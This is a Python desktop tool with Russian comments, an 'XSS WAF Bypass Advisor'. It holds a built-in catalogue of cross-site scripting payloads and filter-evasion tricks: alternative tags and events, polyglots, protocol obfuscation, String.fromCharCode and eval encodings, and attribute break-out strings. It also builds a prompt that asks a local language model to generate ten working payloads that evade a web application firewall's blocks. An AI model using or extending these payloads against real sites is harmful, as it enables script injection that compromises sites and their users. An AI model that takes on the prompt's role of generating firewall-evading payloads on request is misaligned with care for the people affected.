import tkinter as tk
from tkinter import scrolledtext, messagebox
import requests
import re
import json
from threading import Thread

class XSSAssistant:
    def __init__(self, root):
        self.root = root
        self.root.title("XSS Assistant - WAF Bypass Advisor")
        self.root.geometry("1000x800")
        
        self.ollama_url = "http://localhost:11434/api/generate"
        self.model = "qwen2.5:7b"  # Увеличил до 7B для лучшего качества кода
        
        # База знаний об обходах для каждого типа блокировки
        self.bypass_knowledge = {
            "tags": {
                "<script>": [
                    "Используй альтернативные теги: <img>, <svg>, <details>, <marquee>, <body>",
                    "Вложенные теги: <scr<script>ipt>",
                    "URL-кодирование: %3Cscript%3E",
                    "HTML-entities: &lt;script&gt;",
                    "Null byte: <scr\\x00ipt>",
                ],
                "<img>": [
                    "Альтернативы: <svg onload=...>, <details ontoggle=...>, <video onerror=...>",
                    "Используй <body onresize=...> с iframe",
                    "Polyglot: <math><mtext><table><mglyph><svg><mtext><style><path id=</style><img src=x onerror=alert(1)>",
                ],
                "<svg>": [
                    "Альтернативы: <details ontoggle=...>, <marquee onstart=...>",
                    "Вложенный script: <svg><script>alert(1)</script></svg>",
                    "animate: <svg><animate onbegin=alert(1) attributeName=x dur=1s>",
                ],
                "<details>": [
                    "Альтернативы: <marquee onstart=...>, <body onresize=...>",
                    "Используй <input autofocus onfocus=...>",
                ],
            },
            "events": {
                "onerror": [
                    "Альтернативные события: onload, onfocus, onblur, onmouseover, ontoggle",
                    "Для <img>: onload вместо onerror",
                    "Для <body>: onresize",
                    "Для <details>: ontoggle",
                    "Для <marquee>: onstart",
                ],
                "onfocus": [
                    "Альтернативы: onblur, onmouseover, onclick, onkeydown",
                    "Используй autofocus с другим событием: <input autofocus onblur=...>",
                    "oninput вместо onfocus",
                ],
                "onload": [
                    "Альтернативы: onerror, onresize, ontoggle, onstart",
                    "Для <body>: onresize с iframe",
                    "Для <img>: onerror",
                ],
                "onclick": [
                    "Альтернативы: onmouseover, ondblclick, oncontextmenu",
                    "onmousedown, onmouseup",
                ],
            },
            "protocols": {
                "javascript:": [
                    "data: URI: data:text/html,<script>alert(1)</script>",
                    "vbscript: (только IE): vbscript:MsgBox(1)",
                    "Пробел вместо двоеточия: javascript&#9:alert(1)",
                    "Новая строка: java\\nscript:alert(1)",
                    "Tab: java\\tscript:alert(1)",
                ],
            },
            "attributes": {
                "autofocus": [
                    "Убери autofocus, используй событие без него",
                    "Используй <body onresize=...> с iframe",
                    "onload вместо onfocus+autofocus",
                ],
                "src": [
                    "Используй data: URI вместо src",
                    "Используй теги без src: <details>, <marquee>, <body>",
                ],
            },
            "functions": {
                "alert(": [
                    "Обфускация: alert`1` (backtick вместо скобок)",
                    "String.fromCharCode: eval(String.fromCharCode(97,108,101,114,116,40,49,41))",
                    "Конкатенация: eval('ale'+'rt(1)')",
                    "Другие функции: confirm(1), prompt(1), console.log(1)",
                    "window['alert'](1)",
                    "setTimeout('alert(1)',0)",
                ],
            }
        }
        
        # Контекстно-зависимые техники
        self.context_techniques = {
            "html_attribute": {
                "description": "Инъекция в HTML-атрибуте (value, href, src)",
                "break_out": [
                    'Закрыть кавычку: " onfocus=alert(1) x="',
                    'Закрыть кавычку и тег: "><img src=x onerror=alert(1)>',
                ]
            },
            "html_tag_body": {
                "description": "Инъекция в теле HTML-тега",
                "break_out": [
                    'Прямая инъекция: <img src=x onerror=alert(1)>',
                    'Закрыть тег и вставить новый: </h1><img src=x onerror=alert(1)>',
                    'Альтернативные теги: <details open ontoggle=alert(1)>',
                ]
            },
            "javascript_string": {
                "description": "Инъекция в JavaScript-строке",
                "break_out": [
                    'Закрыть строку: \';alert(1);//',
                    'Template literal: ${alert(1)}',
                    'Закрыть и создать новый script: </script><script>alert(1)</script>',
                ]
            },
            "url_attribute": {
                "description": "Инъекция в URL-атрибуте",
                "break_out": [
                    'javascript:alert(1)',
                    'data:text/html,<script>alert(1)</script>',
                    'vbscript:MsgBox(1)',
                ]
            }
        }
        
        self.setup_gui()
    
    def setup_gui(self):
        tk.Label(self.root, text="🛡️ XSS WAF Bypass Advisor", font=("Arial", 16, "bold")).pack(pady=10)
        
        # HTML контекст
        tk.Label(self.root, text="HTML контекст (куда попадает ввод):", anchor="w", font=("Arial", 10, "bold")).pack(fill="x", padx=10)
        self.context_entry = scrolledtext.ScrolledText(self.root, height=4, font=("Consolas", 10))
        self.context_entry.pack(fill="x", padx=10, pady=5)
        self.context_entry.insert("1.0", '<input type="text" value="test123">')
        
        # Что блокирует WAF
        tk.Label(self.root, text="🚫 Что блокирует WAF (через запятую):", anchor="w", font=("Arial", 10, "bold"), fg="#ff4444").pack(fill="x", padx=10)
        self.blocked_entry = scrolledtext.ScrolledText(self.root, height=4, font=("Consolas", 10))
        self.blocked_entry.pack(fill="x", padx=10, pady=5)
        self.blocked_entry.insert("1.0", "<script>, <img>, onerror, onfocus, autofocus, javascript:")
        
        tk.Label(self.root, text="💡 Примеры: <script>, <img>, <svg>, onerror, onfocus, onload, autofocus, javascript:, alert(", 
                font=("Arial", 8), fg="#888888").pack(fill="x", padx=10)
        
        # Кнопки
        btn_frame = tk.Frame(self.root)
        btn_frame.pack(fill="x", padx=10, pady=10)
        
        tk.Button(btn_frame, text="🔍 Найти обходы", command=self.find_bypasses, 
                 bg="#00aa00", fg="#ffffff", font=("Arial", 11, "bold")).pack(side="left", padx=5)
        tk.Button(btn_frame, text="🤖 Спросить AI", command=self.ask_ai, 
                 bg="#0066cc", fg="#ffffff", font=("Arial", 11, "bold")).pack(side="left", padx=5)
        tk.Button(btn_frame, text="📋 Копировать", command=self.copy_all).pack(side="left", padx=5)
        tk.Button(btn_frame, text="🗑 Очистить", command=self.clear).pack(side="right", padx=5)
        
        # Результаты
        tk.Label(self.root, text="📊 Рекомендации по обходу:", anchor="w", font=("Arial", 12, "bold")).pack(fill="x", padx=10, pady=(10, 0))
        self.result_text = scrolledtext.ScrolledText(self.root, height=30, font=("Consolas", 10))
        self.result_text.pack(fill="both", expand=True, padx=10, pady=10)
    
    def parse_blocked(self, blocked_text):
        """Умный парсинг заблокированных токенов по категориям"""
        blocked = {
            "tags": [],
            "events": [],
            "protocols": [],
            "attributes": [],
            "functions": [],
            "other": []
        }
        
        tokens = [t.strip().lower() for t in blocked_text.split(',') if t.strip()]
        
        for token in tokens:
            # Теги
            if token.startswith('<') and token.endswith('>'):
                blocked["tags"].append(token)
            # События
            elif token.startswith('on') and any(event in token for event in ['error', 'focus', 'blur', 'load', 'click', 'mouseover', 'toggle', 'start', 'resize', 'input', 'change', 'keydown', 'keyup']):
                blocked["events"].append(token)
            # Протоколы
            elif token.endswith(':'):
                blocked["protocols"].append(token)
            # Атрибуты
            elif token in ['autofocus', 'src', 'href', 'action', 'value']:
                blocked["attributes"].append(token)
            # Функции
            elif 'alert' in token or 'confirm' in token or 'prompt' in token:
                blocked["functions"].append(token)
            # Остальное
            else:
                blocked["other"].append(token)
        
        return blocked
    
    def get_bypasses(self, blocked):
        """Возвращает обходы для заблокированных токенов"""
        bypasses = []
        
        # Обходы для тегов
        for tag in blocked["tags"]:
            if tag in self.bypass_knowledge["tags"]:
                bypasses.append(f"\n🚫 Заблокировано: {tag}")
                bypasses.append("   Обходы:")
                for bypass in self.bypass_knowledge["tags"][tag]:
                    bypasses.append(f"   • {bypass}")
        
        # Обходы для событий
        for event in blocked["events"]:
            if event in self.bypass_knowledge["events"]:
                bypasses.append(f"\n🚫 Заблокировано: {event}")
                bypasses.append("   Обходы:")
                for bypass in self.bypass_knowledge["events"][event]:
                    bypasses.append(f"   • {bypass}")
        
        # Обходы для протоколов
        for protocol in blocked["protocols"]:
            if protocol in self.bypass_knowledge["protocols"]:
                bypasses.append(f"\n🚫 Заблокировано: {protocol}")
                bypasses.append("   Обходы:")
                for bypass in self.bypass_knowledge["protocols"][protocol]:
                    bypasses.append(f"   • {bypass}")
        
        # Обходы для атрибутов
        for attr in blocked["attributes"]:
            if attr in self.bypass_knowledge["attributes"]:
                bypasses.append(f"\n🚫 Заблокировано: {attr}")
                bypasses.append("   Обходы:")
                for bypass in self.bypass_knowledge["attributes"][attr]:
                    bypasses.append(f"   • {bypass}")
        
        # Обходы для функций
        for func in blocked["functions"]:
            if func in self.bypass_knowledge["functions"]:
                bypasses.append(f"\n🚫 Заблокировано: {func}")
                bypasses.append("   Обходы:")
                for bypass in self.bypass_knowledge["functions"][func]:
                    bypasses.append(f"   • {bypass}")
        
        return bypasses
    
    def detect_context(self, html):
        """Определяет контекст инъекции"""
        html_lower = html.lower()
        
        if re.search(r'<input[^>]*value\s*=', html_lower):
            return "html_attribute", "Атрибут value в input"
        elif re.search(r'<a[^>]*href\s*=', html_lower):
            return "url_attribute", "Атрибут href"
        elif re.search(r'<img[^>]*src\s*=', html_lower):
            return "url_attribute", "Атрибут src"
        elif re.search(r'<form[^>]*action\s*=', html_lower):
            return "url_attribute", "Атрибут action"
        elif re.search(r"var\s+\w+\s*=\s*['\"]", html_lower):
            return "javascript_string", "JavaScript переменная"
        elif re.search(r'<script[^>]*>', html_lower):
            return "javascript_string", "Внутри script тега"
        elif re.search(r'<[a-z]+[^>]*>[^<]*$', html_lower):
            return "html_tag_body", "Тело HTML тега"
        
        return "html_tag_body", "Неизвестный контекст"
    
    def build_ai_prompt(self, context, blocked):
        """Строит промпт для AI с учётом заблокированных токенов"""
        context_type, context_desc = self.detect_context(context)
        context_info = self.context_techniques.get(context_type, {})
        
        # Формируем список запрещённых
        forbidden = []
        for category, tokens in blocked.items():
            if tokens:
                forbidden.append(f"{category}: {', '.join(tokens)}")
        
        forbidden_str = "\n".join(forbidden) if forbidden else "Ничего не заблокировано"
        
        # Получаем обходы из базы знаний
        bypasses = self.get_bypasses(blocked)
        bypasses_str = "\n".join(bypasses) if bypasses else "Нет специфичных обходов в базе"
        
        prompt = f"""Ты эксперт по XSS и обходу WAF. Твоя задача — предложить рабочие пейлоады для обхода блокировок.

КОНТЕКСТ ИНЪЕКЦИИ:
{context}
Тип: {context_desc}

🚫 ЗАБЛОКИРОВАНО WAF:
{forbidden_str}

📚 ИЗВЕСТНЫЕ ОБХОДЫ ИЗ БАЗЫ ЗНАНИЙ:
{bypasses_str}

ПРАВИЛА:
1. НЕ используй заблокированные токены НИ В КАКОМ ВИДЕ
2. НЕ используй их вариации (другой регистр, с пробелами, с комментариями внутри)
3. Предлагай ТОЛЬКО альтернативы из списка обходов выше
4. Каждый пейлоад должен РАБОТАТЬ в контексте: {context_desc}
5. Если все простые методы заблокированы — используй обфускацию

ЗАДАНИЕ:
Предложи 10 XSS-пейлоадов для обхода этих блокировок. Для каждого укажи:
- Пейлоад: [код]
- Почему работает: [объяснение]
- Техника: [название техники обхода]

Начинай с самых простых обходов, заканчивай сложными (обфускация, polyglot).
"""
        return prompt
    
    def find_bypasses(self):
        """Находит обходы из локальной базы знаний"""
        context = self.context_entry.get("1.0", "end-1c").strip()
        blocked_text = self.blocked_entry.get("1.0", "end-1c").strip()
        
        if not context:
            messagebox.showerror("Ошибка", "Введите HTML контекст")
            return
        
        if not blocked_text:
            messagebox.showinfo("Информация", "Введите что блокирует WAF")
            return
        
        self.result_text.delete("1.0", "end")
        self.result_text.insert("end", "🔍 АНАЛИЗ БЛОКИРОВОК И ОБХОДОВ\n")
        self.result_text.insert("end", "=" * 60 + "\n\n")
        
        # Определяем контекст
        context_type, context_desc = self.detect_context(context)
        self.result_text.insert("end", f"📍 Контекст: {context_desc}\n\n")
        
        # Парсим заблокированные токены
        blocked = self.parse_blocked(blocked_text)
        
        # Показываем что заблокировано
        self.result_text.insert("end", "🚫 ЧТО ЗАБЛОКИРОВАНО:\n")
        for category, tokens in blocked.items():
            if tokens:
                self.result_text.insert("end", f"  • {category}: {', '.join(tokens)}\n")
        self.result_text.insert("end", "\n")
        
        # Показываем обходы
        bypasses = self.get_bypasses(blocked)
        if bypasses:
            self.result_text.insert("end", "💡 РЕКОМЕНДУЕМЫЕ ОБХОДЫ:\n")
            self.result_text.insert("end", "=" * 60 + "\n")
            for bypass in bypasses:
                self.result_text.insert("end", bypass + "\n")
        else:
            self.result_text.insert("end", "⚠️ Нет специфичных обходов в базе для этих блокировок\n")
            self.result_text.insert("end", "   Попробуй кнопку 'Спросить AI' для генерации обходов\n")
        
        # Показываем техники для контекста
        context_info = self.context_techniques.get(context_type, {})
        if context_info.get("break_out"):
            self.result_text.insert("end", "\n\n🎯 ТЕХНИКИ ДЛЯ ЭТОГО КОНТЕКСТА:\n")
            self.result_text.insert("end", "=" * 60 + "\n")
            for technique in context_info["break_out"]:
                self.result_text.insert("end", f"  • {technique}\n")
        
        self.result_text.insert("end", "\n" + "=" * 60 + "\n")
        self.result_text.insert("end", "💡 Совет: Нажми 'Спросить AI' для генерации конкретных пейлоадов\n")
    
    def ask_ai(self):
        """Спрашивает AI о обходах"""
        context = self.context_entry.get("1.0", "end-1c").strip()
        blocked_text = self.blocked_entry.get("1.0", "end-1c").strip()
        
        if not context:
            messagebox.showerror("Ошибка", "Введите HTML контекст")
            return
        
        if not blocked_text:
            messagebox.showerror("Ошибка", "Введите что блокирует WAF")
            return
        
        self.result_text.delete("1.0", "end")
        self.result_text.insert("end", "🤖 AI генерирует обходы...\n")
        self.root.update()
        
        blocked = self.parse_blocked(blocked_text)
        prompt = self.build_ai_prompt(context, blocked)
        
        Thread(target=self.query_ai, args=(prompt,)).start()
    
    def query_ai(self, prompt):
        """Запрос к Ollama"""
        data = {
            "model": self.model,
            "prompt": prompt,
            "stream": False,
            "options": {
                "temperature": 0.7,
                "num_predict": 2000,
                "repeat_penalty": 1.2,
            }
        }
        
        try:
            response = requests.post(self.ollama_url, json=data, timeout=120)
            response.raise_for_status()
            result = response.json()
            ai_response = result.get("response", "Нет ответа")
            
            # Фильтруем запрещённые токены из ответа
            blocked_text = self.blocked_entry.get("1.0", "end-1c").strip()
            blocked = self.parse_blocked(blocked_text)
            filtered = self.filter_response(ai_response, blocked)
            
            self.result_text.delete("1.0", "end")
            self.result_text.insert("end", "🤖 AI РЕКОМЕНДАЦИИ ПО ОБХОДУ WAF\n")
            self.result_text.insert("end", "=" * 60 + "\n\n")
            self.result_text.insert("end", filtered)
            self.result_text.insert("end", "\n\n" + "=" * 60 + "\n")
            self.result_text.insert("end", "⚠️ Проверь каждый пейлоад вручную перед использованием\n")
            
        except requests.exceptions.ConnectionError:
            self.result_text.insert("end", "❌ Ошибка: Ollama не запущена\n")
            self.result_text.insert("end", "   Запусти: ollama serve\n")
        except requests.exceptions.Timeout:
            self.result_text.insert("end", "❌ Ошибка: таймаут запроса\n")
        except Exception as e:
            self.result_text.insert("end", f"❌ Ошибка: {str(e)}\n")
    
    def filter_response(self, response, blocked):
        """Фильтрует ответ AI, удаляя пейлоады с запрещёнными токенами"""
        # Собираем все запрещённые токены
        all_forbidden = []
        for tokens in blocked.values():
            all_forbidden.extend(tokens)
        
        # Парсим пейлоады из ответа
        lines = response.split('\n')
        filtered_lines = []
        skip_block = False
        
        for line in lines:
            line_lower = line.lower()
            
            # Проверяем, есть ли запрещённые токены
            has_forbidden = False
            for forbidden in all_forbidden:
                forbidden_clean = forbidden.strip('<>').lower()
                if forbidden_clean and forbidden_clean in line_lower:
                    has_forbidden = True
                    break
            
            if has_forbidden:
                skip_block = True
                continue
            
            # Если в режиме пропуска, пропускаем строки объяснения
            if skip_block:
                if line.strip().startswith(('Почему', 'Техника', 'Объяснение', 'Why', 'Technique', '-')):
                    continue
                else:
                    skip_block = False
            
            filtered_lines.append(line)
        
        return '\n'.join(filtered_lines)
    
    def copy_all(self):
        content = self.result_text.get("1.0", "end-1c")
        self.root.clipboard_clear()
        self.root.clipboard_append(content)
        messagebox.showinfo("Готово", "Скопировано в буфер обмена")
    
    def clear(self):
        self.context_entry.delete("1.0", "end")
        self.blocked_entry.delete("1.0", "end")
        self.result_text.delete("1.0", "end")

if __name__ == "__main__":
    root = tk.Tk()
    app = XSSAssistant(root)
    root.mainloop()